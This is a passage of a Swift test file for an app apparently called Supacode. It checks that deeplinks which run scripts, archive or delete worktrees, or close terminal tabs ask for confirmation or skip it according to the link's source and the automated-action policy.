    let store = makeStore(worktree: worktree)
    await store.send(.deeplink(.worktree(id: worktree.id, action: .archive)))
    await store.send(.deeplinkInputConfirmation(.presented(.linkSettingsTapped)))
    await store.receive(\.settings.setSelection)
    #expect(store.state.settings.selection == .developer)
    #expect(store.state.deeplinkInputConfirmation != nil)
  }

  @Test(.dependencies) func backgroundTabCloseLeavesFocusAlone() async {
    let worktree = makeWorktree()
    let tabID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    // Closing a tab confirms by default; bypass so the command actually dispatches.
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
      $0.terminalClient.tabExists = { _, _ in true }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .tabDestroy(tabID: tabID), background: true), source: .socket)
    )
    await store.finish()
    let closedUnfocused = sent.value.contains {
      if case .destroyTab(_, _, let focusing) = $0 { return focusing == false }
      return false
    }
    #expect(closedUnfocused)
  }

  /// The confirm path re-enters `worktreeActionEffect` without the original
  /// deeplink, so the opt-out has to survive on the dialog state or a confirmed
  /// command would focus while an auto-approved one would not.
  @Test(.dependencies) func backgroundSurvivesInputConfirmation() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .tabNew(input: "npm test", id: nil, title: nil), background: true)
      )
    )
    #expect(store.state.deeplinkInputConfirmation?.background == true)
  }

  @Test(.dependencies) func foregroundConfirmationCarriesFocusingIntent() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .tabNew(input: "npm test", id: nil, title: nil)))
    )
    #expect(store.state.deeplinkInputConfirmation?.background == false)
  }

  @Test(.dependencies) func archiveWorktreeDeeplinkShowsConfirmation() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    // Default policy `.cliOnly` does not bypass a URL-scheme deeplink, so it prompts.
    await store.send(.deeplink(.worktree(id: worktree.id, action: .archive)))
    #expect(store.state.deeplinkInputConfirmation?.question.title == "Archive wt-1?")
    #expect(store.state.deeplinkInputConfirmation?.action == .archive)
  }

  @Test(.dependencies) func archiveWorktreeDeeplinkSkipsConfirmationWhenPolicyAllows() async {
    let worktree = makeWorktree()
    clearArchiveScript(for: worktree)
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.date = .constant(Date(timeIntervalSince1970: 1_000_000))
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .archive), source: .socket))
    #expect(store.state.deeplinkInputConfirmation == nil)
    await store.receive(\.repositories.archiveWorktreeConfirmed)
  }

  @Test(.dependencies) func archiveWorktreeSocketDeeplinkSkipsConfirmationUnderCLIOnly() async {
    let worktree = makeWorktree()
    clearArchiveScript(for: worktree)
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.date = .constant(Date(timeIntervalSince1970: 1_000_000))
    }
    store.exhaustivity = .off

    // `.cliOnly` (the default) bypasses for a socket command.
    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .archive), source: .socket))
    #expect(store.state.deeplinkInputConfirmation == nil)
    await store.receive(\.repositories.archiveWorktreeConfirmed)
  }

  @Test(.dependencies) func mergedPullRequestAlsoAsks() async {
    let worktree = makeWorktree()
    clearArchiveScript(for: worktree)
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .never
    var repositories = makeRepositoriesState(worktree: worktree)
    repositories.reconcileSidebarForTesting()
    repositories.setWorktreeInfoForTesting(id: worktree.id, pullRequest: makeMergedPullRequest())
    let store = TestStore(
      initialState: AppFeature.State(repositories: repositories, settings: settings)
    ) {
      AppFeature()
    } withDependencies: {
      $0.date = .constant(Date(timeIntervalSince1970: 1_000_000))
    }
    store.exhaustivity = .off

    // A merged pull request says nothing about what runs in the worktree.
    await store.send(.deeplink(.worktree(id: worktree.id, action: .archive)))
    #expect(store.state.deeplinkInputConfirmation?.question.button == "Archive")
  }

  @Test(.dependencies) func archiveMainWorktreeDeeplinkRejected() async {
    let main = makeWorktree(id: "/tmp/repo", name: "main")
    let store = makeStore(worktree: main)

    await store.send(.deeplink(.worktree(id: main.id, action: .archive), source: .socket))
    #expect(!store.state.repositories.messages.isEmpty)
    #expect(store.state.deeplinkInputConfirmation == nil)
    #expect(store.state.pendingCommandAcks.isEmpty)
  }

  @Test(.dependencies) func archiveWorktreeDeeplinkWithUnknownIDShowsAlert() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: "/nonexistent", action: .archive)))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func deleteWorktreeDeeplinkAsksTheDeletionQuestion() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)
    store.dependencies.continuousClock = TestClock()

    await store.send(.deeplink(.worktree(id: worktree.id, action: .delete)))
    await store.receive(\.repositories.requestDeleteSidebarItems)
    #expect(store.state.repositories.deletionQuestion?.title == "Delete wt-1?")
    #expect(store.state.deeplinkInputConfirmation == nil)
  }

  @Test(.dependencies) func deeplinkConfirmationNamesCustomizedRepositoryTitle() async {
    let worktree = makeWorktree()
    var repositoriesState = makeRepositoriesState(worktree: worktree)
    repositoriesState.$sidebar.withLock { sidebar in
      sidebar.sections[Repository.ID("/tmp/repo"), default: .init()].title = "Backend"
    }
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositoriesState,
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .archive)))
    #expect(store.state.deeplinkInputConfirmation?.place == "Backend")
  }

  @Test(.dependencies) func deleteWorktreeDeeplinkSkipsConfirmationWhenSettingEnabled() async {
    let worktree = makeWorktree()
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    }
    store.dependencies.uuid = .incrementing
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .delete), source: .socket))
    #expect(store.state.deeplinkInputConfirmation == nil)
    await store.receive(\.repositories.deleteSidebarItemConfirmed)
  }

  @Test(.dependencies) func deleteMainWorktreeDeeplinkShowsDeleteNotAllowed() async {
    let mainWorktree = makeWorktree(id: "/tmp/repo", name: "repo")
    let store = makeStore(worktree: mainWorktree)

    await store.send(.deeplink(.worktree(id: mainWorktree.id, action: .delete)))
    #expect(store.state.deeplinkInputConfirmation == nil)
    #expect(!store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func deleteFolderDeeplinkRoutesToFolderAlertPipeline() async {
    // Regression: folders have a synthetic main-worktree
    // (`workingDirectory == rootURL`), so the `isMainWorktree` gate
    // in the deeplink handler used to reject them with a
    // "main worktree not allowed" alert — making folders
    // undeletable via deeplink. Fix routes folder targets to
    // `.requestDeleteSidebarItems([target])` so the 3-button
    // folder confirmation fires.
    let folderRoot = "/tmp/folder-deeplink-\(UUID().uuidString)"
    let folderURL = URL(fileURLWithPath: folderRoot)
    let folderWorktree = Worktree(
      id: Repository.folderWorktreeID(for: folderURL),
      kind: .folder,
      name: Repository.name(for: folderURL),
      detail: "",
      workingDirectory: folderURL,
      repositoryRootURL: folderURL
    )
    let folderRepo = Repository(
      id: RepositoryID(folderRoot),
      rootURL: folderURL,
      name: Repository.name(for: folderURL),
      worktrees: [folderWorktree],
      isGitRepository: false
    )
    var repositoriesState = RepositoriesFeature.State()
    repositoriesState.repositories = [folderRepo]
    repositoriesState.repositoryRoots = [folderURL]
    repositoriesState.isInitialLoadComplete = true
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositoriesState,
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: folderWorktree.id, action: .delete)))
    await store.receive(\.repositories.requestDeleteSidebarItems)
    let question = store.state.repositories.removalQuestion
    #expect(question?.text.hasPrefix("A link opened outside Supacode asks for this.") == true)
    // Nothing that a link opened answers to a key that removes.
    let actions = question?.actions(cancel: {}, send: { _ in }) ?? []
    let onlyCancelHasKeys = actions.filter { $0.title != "Cancel" }.allSatisfy(\.shortcuts.isEmpty)
    #expect(onlyCancelHasKeys)
  }

  @Test(.dependencies) func deleteWorktreeDeeplinkWithUnknownIDShowsAlert() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: "/nonexistent", action: .delete)))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func unarchiveWorktreeDeeplink() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .unarchive)))
    await store.receive(\.repositories.unarchiveWorktree)
  }

  @Test(.dependencies) func stopWorktreeDeeplink() async {
    let worktree = makeWorktree()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .stop), source: .socket))
    await store.receive(\.repositories.selectWorktree)
    await store.finish()
    let stoppedTarget = sent.value.contains {
      if case .stopRunScript(let target, _) = $0 { return target.id == worktree.id }
      return false
    }
    #expect(stoppedTarget)
  }

  /// Bare `stop` used to read the selected worktree, so a backgrounded call
  /// would have stopped whatever the user happened to be looking at.
  @Test(.dependencies) func stopWorktreeDeeplinkTargetsNamedWorktreeWhenBackgrounded() async {
    let worktree = makeWorktree()
    let target = makeWorktree(id: "/tmp/repo/wt-2", name: "wt-2")
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktrees: [worktree, target], selected: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in sent.withValue { $0.append(command) } }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: target.id, action: .stop, background: true), source: .socket))
    await store.finish()
    #expect(store.state.repositories.selection == .worktree(worktree.id))
    let stoppedTarget = sent.value.contains {
      if case .stopRunScript(let stopped, _) = $0 { return stopped.id == target.id }
      return false
    }
    #expect(stoppedTarget)
  }

  // MARK: - Named script deeplinks.

  @Test(.dependencies) func runScriptDeeplinkShowsConfirmation() async {
    let worktree = makeWorktree()
    let definition = ScriptDefinition(kind: .test, name: "Test", command: "npm test")
    let rootURL = worktree.repositoryRootURL
    @Shared(.repositorySettings(rootURL)) var persisted = .default
    $persisted.withLock { $0.scripts = [definition] }
    defer { $persisted.withLock { $0.scripts = [] } }
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .runScript(scriptID: definition.id))))
    #expect(store.state.deeplinkInputConfirmation?.question.command == "npm test")
    #expect(store.state.deeplinkInputConfirmation?.action == .runScript(scriptID: definition.id))
  }

  @Test(.dependencies) func runScriptDeeplinkSkipsConfirmationWhenPolicyAllows() async {
    let worktree = makeWorktree()
    let definition = ScriptDefinition(kind: .test, name: "Test", command: "npm test")
    let rootURL = worktree.repositoryRootURL
    @Shared(.repositorySettings(rootURL)) var persisted = .default
    $persisted.withLock { $0.scripts = [definition] }
    defer { $persisted.withLock { $0.scripts = [] } }
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .runScript(scriptID: definition.id)), source: .socket))
    await store.finish()

    #expect(store.state.deeplinkInputConfirmation == nil)
    let hasRun = sent.value.contains(where: {
      if case .runBlockingScript(_, .script(let sentDefinition), _, _) = $0 {
        return sentDefinition.id == definition.id
      }
      return false
    })
    #expect(hasRun)
  }

  @Test(.dependencies) func runScriptDeeplinkWithUnknownScriptShowsAlert() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .runScript(scriptID: UUID()))))
    #expect(!store.state.repositories.messages.isEmpty)
    #expect(store.state.deeplinkInputConfirmation == nil)
  }

  @Test(.dependencies) func failuresOfDifferentTargetsHideNoneOfThem() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)
    let links: [Deeplink] = [
      .worktree(id: "/tmp/gone-a", action: .run),
      .worktree(id: "/tmp/gone-b", action: .run),
      .worktree(id: worktree.id, action: .runScript(scriptID: UUID())),
      .worktree(id: worktree.id, action: .runScript(scriptID: UUID())),
    ]
    for link in links + links { await store.send(.deeplink(link)) }
    #expect(
      store.state.repositories.messages.map(\.title)
        == ["Worktree not found", "Worktree not found", "Script not found", "Script not found"])
    await store.skipReceivedActions(strict: false)
  }

  @Test(.dependencies) func stopScriptDeeplinkSendsStopCommand() async {
    let worktree = makeWorktree()
    let definition = ScriptDefinition(kind: .test, name: "Test", command: "npm test")
    let rootURL = worktree.repositoryRootURL
    @Shared(.repositorySettings(rootURL)) var persisted = .default
    $persisted.withLock { $0.scripts = [definition] }
    defer { $persisted.withLock { $0.scripts = [] } }
    var repositories = makeRepositoriesState(worktree: worktree)
    repositories.reconcileSidebarForTesting()
    repositories.sidebarItems[id: worktree.id]?.runningScripts[id: definition.id] =
      .init(id: definition.id, tint: definition.resolvedTintColor)
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(repositories: repositories, settings: SettingsFeature.State())
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .stopScript(scriptID: definition.id)), source: .socket))
    await store.finish()

    #expect(store.state.deeplinkInputConfirmation == nil)
    let hasStop = sent.value.contains(where: {
      if case .stopScript(_, let definitionID, _) = $0 { return definitionID == definition.id }
      return false
    })
    #expect(hasStop)
  }

  @Test(.dependencies) func stopScriptDeeplinkWithUnknownScriptShowsAlert() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .stopScript(scriptID: UUID())), source: .socket))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func runScriptDeeplinkResolvesGlobalScript() async {
    let worktree = makeWorktree()
    let globalScript = ScriptDefinition(kind: .custom, name: "Lint", command: "make lint")
    @Shared(.settingsFile) var settingsFile
    $settingsFile.withLock { $0.global.globalScripts = [globalScript] }
    defer { $settingsFile.withLock { $0.global.globalScripts = [] } }
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .runScript(scriptID: globalScript.id)), source: .socket))
    await store.finish()

    let hasRun = sent.value.contains(where: {
      if case .runBlockingScript(_, .script(let definition), _, _) = $0 {
        return definition.id == globalScript.id
      }
      return false
    })
    #expect(hasRun)
    #expect(store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func stopScriptDeeplinkResolvesGlobalScript() async {
    let worktree = makeWorktree()
    let globalScript = ScriptDefinition(kind: .custom, name: "Lint", command: "make lint")
    @Shared(.settingsFile) var settingsFile
    $settingsFile.withLock { $0.global.globalScripts = [globalScript] }
    defer { $settingsFile.withLock { $0.global.globalScripts = [] } }
    var repositories = makeRepositoriesState(worktree: worktree)
    repositories.reconcileSidebarForTesting()
    repositories.sidebarItems[id: worktree.id]?.runningScripts[id: globalScript.id] =
      .init(id: globalScript.id, tint: globalScript.resolvedTintColor)
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(repositories: repositories, settings: SettingsFeature.State())
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .stopScript(scriptID: globalScript.id)), source: .socket))
    await store.finish()

    let hasStop = sent.value.contains(where: {
      if case .stopScript(_, let definitionID, _) = $0 { return definitionID == globalScript.id }
      return false
    })
    #expect(hasStop)
    #expect(store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func runScriptDeeplinkPrefersRepoOnIDCollision() async {
    let sharedID = UUID()
    let repoScript = ScriptDefinition(id: sharedID, kind: .test, name: "Repo", command: "echo repo")
    let globalScript = ScriptDefinition(id: sharedID, kind: .custom, name: "Global", command: "echo global")
    let worktree = makeWorktree()
    let rootURL = worktree.repositoryRootURL
    @Shared(.repositorySettings(rootURL)) var persisted = .default
    $persisted.withLock { $0.scripts = [repoScript] }
    defer { $persisted.withLock { $0.scripts = [] } }
    @Shared(.settingsFile) var settingsFile
    $settingsFile.withLock { $0.global.globalScripts = [globalScript] }
    defer { $settingsFile.withLock { $0.global.globalScripts = [] } }
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .runScript(scriptID: sharedID)), source: .socket))
    await store.finish()

    let runCommands = sent.value.compactMap { command -> ScriptDefinition? in
      if case .runBlockingScript(_, .script(let def), _, _) = command { return def }
      return nil
    }
    #expect(runCommands.count == 1)
    #expect(runCommands.first?.command == "echo repo")
  }

  @Test(.dependencies) func stopScriptDeeplinkWhenNotRunningShowsAlert() async {
    // A user running `supacode worktree stop --script <uuid>` for a script
    // that isn't currently running should get an explicit alert, not a
    // silent success that misleads the CLI into reporting ok:true.
    let worktree = makeWorktree()
    let definition = ScriptDefinition(kind: .test, name: "Test", command: "npm test")
    let rootURL = worktree.repositoryRootURL
    @Shared(.repositorySettings(rootURL)) var persisted = .default
    $persisted.withLock { $0.scripts = [definition] }
    defer { $persisted.withLock { $0.scripts = [] } }
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .stopScript(scriptID: definition.id)), source: .socket))
    #expect(!store.state.repositories.messages.isEmpty)
    let didStop = sent.value.contains(where: {
      if case .stopScript = $0 { return true }
      return false
    })
    #expect(!didStop)
  }

  @Test(.dependencies) func runScriptDeeplinkWithEmptyCommandShowsAlert() async {
    let worktree = makeWorktree()
    let definition = ScriptDefinition(kind: .test, name: "Test", command: "   ")
    let rootURL = worktree.repositoryRootURL
    @Shared(.repositorySettings(rootURL)) var persisted = .default
    $persisted.withLock { $0.scripts = [definition] }
    defer { $persisted.withLock { $0.scripts = [] } }
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .runScript(scriptID: definition.id)), source: .socket))
    #expect(!store.state.repositories.messages.isEmpty)
    let didRun = sent.value.contains(where: {
      if case .runBlockingScript = $0 { return true }
      return false
    })
    #expect(!didRun)
  }

  @Test(.dependencies) func runScriptDeeplinkWhenAlreadyRunningShowsAlert() async {
    let worktree = makeWorktree()
    let definition = ScriptDefinition(kind: .test, name: "Test", command: "npm test")
    let rootURL = worktree.repositoryRootURL
    @Shared(.repositorySettings(rootURL)) var persisted = .default
    $persisted.withLock { $0.scripts = [definition] }
    defer { $persisted.withLock { $0.scripts = [] } }
    var repositories = makeRepositoriesState(worktree: worktree)
    repositories.reconcileSidebarForTesting()
    repositories.sidebarItems[id: worktree.id]?.runningScripts[id: definition.id] =
      .init(id: definition.id, tint: definition.resolvedTintColor)
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let sent = LockIsolated<[TerminalClient.Command]>([])
    let store = TestStore(
      initialState: AppFeature.State(repositories: repositories, settings: settings)
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .runScript(scriptID: definition.id)), source: .socket))
    #expect(!store.state.repositories.messages.isEmpty)
    let didRun = sent.value.contains(where: {
      if case .runBlockingScript = $0 { return true }
      return false
    })
    #expect(!didRun)
  }

  @Test(.dependencies) func runScriptConfirmationAcceptedDispatchesCommand() async {
    let worktree = makeWorktree()
    let definition = ScriptDefinition(kind: .test, name: "Test", command: "npm test")
    let rootURL = worktree.repositoryRootURL
    @Shared(.repositorySettings(rootURL)) var persisted = .default
    $persisted.withLock { $0.scripts = [definition] }
    defer { $persisted.withLock { $0.scripts = [] } }
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State()
    )
    initialState.deeplinkInputConfirmation = DeeplinkInputConfirmationFeature.State(
      worktreeID: worktree.id,
      question: .command(definition.command),
      action: .runScript(scriptID: definition.id)
    )
    let store = TestStore(initialState: initialState) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplinkInputConfirmation(
        .presented(
          .delegate(
            .confirm))
      )
    ) {
      $0.deeplinkInputConfirmation = nil
    }
    await store.finish()

    let hasRun = sent.value.contains(where: {
      if case .runBlockingScript(_, .script(let sentDefinition), _, _) = $0 {
        return sentDefinition.id == definition.id
      }
      return false
    })
    #expect(hasRun)
  }

  @Test(.dependencies) func stopScriptSocketDeeplinkSendsErrorWhenNotRunning() async {
    // Regression guard: stopping a script that exists but isn't running
    // must surface an error on the socket responseFD so the CLI exits
    // non-zero instead of reporting a false positive.
    let worktree = makeWorktree()
    let definition = ScriptDefinition(kind: .test, name: "Test", command: "npm test")
    let rootURL = worktree.repositoryRootURL
    @Shared(.repositorySettings(rootURL)) var persisted = .default
    $persisted.withLock { $0.scripts = [definition] }
    defer { $persisted.withLock { $0.scripts = [] } }
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off
    let (readFD, writeFD) = makePipe()
    defer { close(readFD) }

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .stopScript(scriptID: definition.id)),
        source: .socket,
        responseFD: writeFD
      )
    )
    await store.finish()

    let response = readPipeJSON(readFD)
    #expect(response?["ok"] as? Bool == false)
    #expect((response?["error"] as? String)?.isEmpty == false)
  }

  @Test(.dependencies) func runScriptSocketDeeplinkStoresResponseFDInConfirmation() async {
    let worktree = makeWorktree()
    let definition = ScriptDefinition(kind: .test, name: "Test", command: "npm test")
    let rootURL = worktree.repositoryRootURL
    @Shared(.repositorySettings(rootURL)) var persisted = .default
    $persisted.withLock { $0.scripts = [definition] }
    defer { $persisted.withLock { $0.scripts = [] } }
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .never
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings
      )
    ) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .runScript(scriptID: definition.id)),
        source: .socket,
        responseFD: 42,
        timeoutSeconds: 0
      )
    )
    #expect(store.state.deeplinkInputConfirmation?.responseFD == 42)
    #expect(store.state.deeplinkInputConfirmation?.action == .runScript(scriptID: definition.id))
  }

  // MARK: - Help deeplink.

  @Test(.dependencies) func helpDeeplinkSetsReferenceRequested() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.help)) {
      $0.isDeeplinkReferenceRequested = true
    }
  }

  @Test(.dependencies) func deeplinkReferenceOpenedResetsFlag() async {
    let worktree = makeWorktree()
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(),
    )
    initialState.isDeeplinkReferenceRequested = true
    let store = TestStore(initialState: initialState) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplinkReferenceOpened) {
      $0.isDeeplinkReferenceRequested = false
    }
  }

  // MARK: - Destructive deeplink actions.

  @Test(.dependencies) func tabDestroyShowsConfirmationWhenSettingDisabled() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let store = makeStore(worktree: worktree)

    await store.send(.deeplink(.worktree(id: worktree.id, action: .tabDestroy(tabID: tabUUID))))
    #expect(store.state.deeplinkInputConfirmation != nil)
  }

  @Test(.dependencies) func tabDestroySkipsConfirmationWhenSettingEnabled() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in true }
    }
    store.exhaustivity = .off

    await store.send(.deeplink(.worktree(id: worktree.id, action: .tabDestroy(tabID: tabUUID)), source: .socket))
    #expect(store.state.deeplinkInputConfirmation == nil)
    let hasDestroy = sent.value.contains(where: {
      if case .destroyTab = $0 { return true }
      return false
    })
    #expect(hasDestroy)
  }

  @Test(.dependencies) func surfaceDestroyShowsConfirmationWhenSettingDisabled() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let surfaceUUID = UUID()
    let store = makeStore(worktree: worktree)

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .surfaceDestroy(tabID: tabUUID, surfaceID: surfaceUUID))))
    #expect(store.state.deeplinkInputConfirmation != nil)
  }

  @Test(.dependencies) func surfaceDestroySkipsConfirmationWhenSettingEnabled() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let surfaceUUID = UUID()
    let sent = LockIsolated<[TerminalClient.Command]>([])
    var settings = SettingsFeature.State()
    settings.automatedActionPolicy = .cliOnly
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: settings,
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.send = { command in
        sent.withValue { $0.append(command) }
      }
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.surfaceExists = { _, _, _ in true }
      $0.terminalClient.surfaceExistsInWorktree = { _, _ in true }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(id: worktree.id, action: .surfaceDestroy(tabID: tabUUID, surfaceID: surfaceUUID)), source: .socket))
    #expect(store.state.deeplinkInputConfirmation == nil)
    let hasDestroy = sent.value.contains(where: {
      if case .destroySurface = $0 { return true }
      return false
    })
    #expect(hasDestroy)
  }

  @Test(.dependencies) func tabSendFromAURLAsksBeforeTyping() async {
    let worktree = makeWorktree()
    let store = makeStore(worktree: worktree)

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .tabSend(tabID: UUID(), input: "run the tests"))))
    #expect(store.state.deeplinkInputConfirmation?.question.command == "run the tests")
  }

  @Test(.dependencies) func surfaceWithInputShowsConfirmation() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let surfaceUUID = UUID()
    let store = makeStore(worktree: worktree)

    await store.send(
      .deeplink(
        .worktree(
          id: worktree.id, action: .surface(tabID: tabUUID, surfaceID: surfaceUUID, input: "echo test"))))
    #expect(store.state.deeplinkInputConfirmation != nil)
    #expect(store.state.deeplinkInputConfirmation?.question.command == "echo test")
  }

